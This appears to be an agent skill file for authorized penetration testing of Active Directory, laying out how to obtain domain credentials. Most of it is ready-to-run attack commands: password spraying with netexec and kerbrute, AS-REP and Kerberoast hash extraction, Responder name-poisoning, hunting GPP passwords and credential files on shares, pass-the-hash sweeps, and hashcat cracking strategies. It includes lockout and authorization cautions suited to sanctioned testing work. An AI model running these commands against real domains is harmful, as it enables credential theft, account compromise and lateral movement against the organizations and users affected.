---
name: ad-credential-access
description: Obtain the first (or next) set of domain credentials — password spraying within the lockout policy, AS-REP roasting, Kerberoasting (standard and targeted), LLMNR/NBT-NS/mDNS/WPAD poisoning, pre-created computer accounts, SYSVOL/GPP and share-hosted secrets, credential reuse across hosts, and offline cracking strategy. Use whenever the engagement needs a credential it does not yet have, or a new password/hash must be recovered to move forward.
---

# AD credential access

Read `ad-engagement-contract` first — §3 (lockout policy) is mandatory before any authentication attempt.

## 0. Pre-flight, every time

```bash
netexec smb <dc> -u '' -p '' --pass-pol     # or authenticated
```
Cap attempts at `lockoutThreshold - 2` per `observationWindow`. Write the policy into the finding.

## 1. Password spraying (LOCKOUT-RISKY)

One password across many users — never many passwords against one user.

```bash
# Kerberos pre-auth spray: no 4625, and no lockout on some configs — still pace it
kerbrute passwordspray -d corp.local --dc <dc> users.txt 'Autumn2025!'
# SMB / LDAP
netexec smb <dc> -u users.txt -p 'Autumn2025!' --continue-on-success
netexec ldap <dc> -u users.txt -p 'Autumn2025!' --continue-on-success
```

Password candidates that actually land: `<Season><Year>!`, `<Company>@<Year>`, `Welcome1`, `Changeme123`, the company name + `123`, the month in Portuguese/English, and **username = password** (`netexec smb <dc> -u users.txt -p users.txt --no-bruteforce --continue-on-success`).

Also spray the *machine* dimension: `--local-auth` against a host list finds a reused local admin password across the estate.

**DECISION POINT** — a hit that is a domain user → go to §2/§3 and re-run `ad-recon-enum` as that user. A hit that is `Pwn3d!` on a host → `ad-credential-dumping`.

Watch `badPwdCount` as you go when you have read access:
```bash
netexec ldap <dc> -u <user> -p <pass> --query '(sAMAccountName=victim)' 'badPwdCount lockoutTime'
```

## 2. AS-REP roasting (BENIGN)

Accounts with `DONT_REQ_PREAUTH` hand out an encrypted blob to anyone.

```bash
# no credentials needed, just usernames
impacket-GetNPUsers -dc-ip <dc> -usersfile users.txt -format hashcat -outputfile asrep.txt 'corp.local/'
# with credentials, enumerate them properly
netexec ldap <dc> -u <user> -p <pass> --asreproast asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt -r best64.rule
```

If you hold `GenericAll`/`GenericWrite` over a user you can *set* `DONT_REQ_PREAUTH`, roast, and unset it — **STATE-CHANGING**: record the prior `userAccountControl`, authorize, revert.

## 3. Kerberoasting (BENIGN; targeted variant is STATE-CHANGING)

```bash
impacket-GetUserSPNs -request -dc-ip <dc> 'corp.local/<user>:<pass>' -outputfile kerb.txt
netexec ldap <dc> -u <user> -p <pass> --kerberoasting kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt -r best64.rule     # RC4 TGS
hashcat -m 19600 kerb.txt ...                            # AES128   -m 19700 AES256
```

Triage before cracking: check `pwdLastSet` (old = likely weak), `msDS-SupportedEncryptionTypes` (RC4 cracks far faster), and skip gMSA/computer accounts — 120-char random passwords are not crackable, note them as good posture.

Targeted Kerberoast (needs write over the victim's `servicePrincipalName`):
```bash
targetedKerberoast.py -d corp.local -u <user> -p <pass> --request-user <victim>
```
It adds and removes the SPN; verify the removal and log it.

## 4. Network poisoning (LOCKOUT-SAFE but NOISY and STATE-ADJACENT)

Requires being on a broadcast segment with the victims. Authorize explicitly — you are answering other people's name lookups.

```bash
sudo responder -I <iface> -dwv            # LLMNR / NBT-NS / mDNS, captures NetNTLMv2
sudo responder -I <iface> -A              # analyze-only: observe without answering (safest first step)
hashcat -m 5600 netntlmv2.txt rockyou.txt -r best64.rule
```

Prefer `-A` (analyze) first and report the *exposure* even if you never answer. If signing is off on targets, do not crack — **relay** instead: `ad-coercion-relay`.

Related: WPAD, ADIDNS spoofing (adding a DNS record as a domain user via `dnstool.py` — **STATE-CHANGING**), IPv6/mitm6 DHCPv6 takeover (very invasive; authorize specifically).

## 5. Secrets already lying in the domain

```bash
# GPP cpassword in SYSVOL (decryptable, key is public)
netexec smb <dc> -u <user> -p <pass> -M gpp_password -M gpp_autologin
# every readable share, hunting for credential files
netexec smb <cidr> -u <user> -p <pass> -M spider_plus --share-exclude 'IPC$,print$'
# object descriptions and comments
netexec ldap <dc> -u <user> -p <pass> -M user-desc
# pre-created computer accounts: password == sAMAccountName (lowercase, no $)
netexec smb <dc> -u 'HOST$' -p 'host' 
```

Look for: `unattend.xml`, `sysprep.inf`, `Autologon` registry exports, `web.config`, `*.ps1` with `ConvertTo-SecureString`, `.kdbx`/KeePass, `.rdg` RDP manager files, `id_rsa`, `credentials.xml`, Jenkins/Ansible vault files, backup scripts, `.bat` with `net use`.

## 6. Credential reuse and validation

Any recovered secret must be *validated* and then *spread*:

```bash
netexec smb <cidr> -u <user> -p '<pass>' --continue-on-success     # where does it work?
netexec smb <cidr> -u <user> -H '<nthash>' --continue-on-success   # pass-the-hash sweep
netexec winrm <cidr> -u <user> -p '<pass>'
netexec mssql <cidr> -u <user> -p '<pass>'
```

`Pwn3d!` = local admin → `ad-credential-dumping`. New domain user → re-run `ad-recon-enum` and BloodHound as that identity: the graph changes.

## 7. Cracking strategy

Tier the effort instead of brute-forcing blindly:
1. wordlist + `best64`/`OneRuleToRuleThemAll`
2. company-specific wordlist (`cewl` the public site, product names, local football clubs, city names)
3. masks derived from the observed policy (`?u?l?l?l?l?l?d?d!`)
4. keyspace only where the policy makes it feasible

Report the *time to crack* — "recovered in 40 seconds from a public wordlist" is the sentence that changes a password policy.

## 8. Findings and artifacts

Each credential finding must carry: the account, how it was obtained, the lockout policy in force, the cracking cost, and where the credential works. Say explicitly which artifact you now hold, in the words of `ad-engagement-contract` §6 — "recovered credential for CORP\\svc_sql" (**portable**), "NTLM hash for CORP\\jdoe" (**portable**), "TGT for CORP\\svc_sql" (**realm**). Set `chains_from` to the finding that gave you the material (e.g. the recon finding that listed the SPN, or the poisoning finding that yielded the NetNTLMv2).
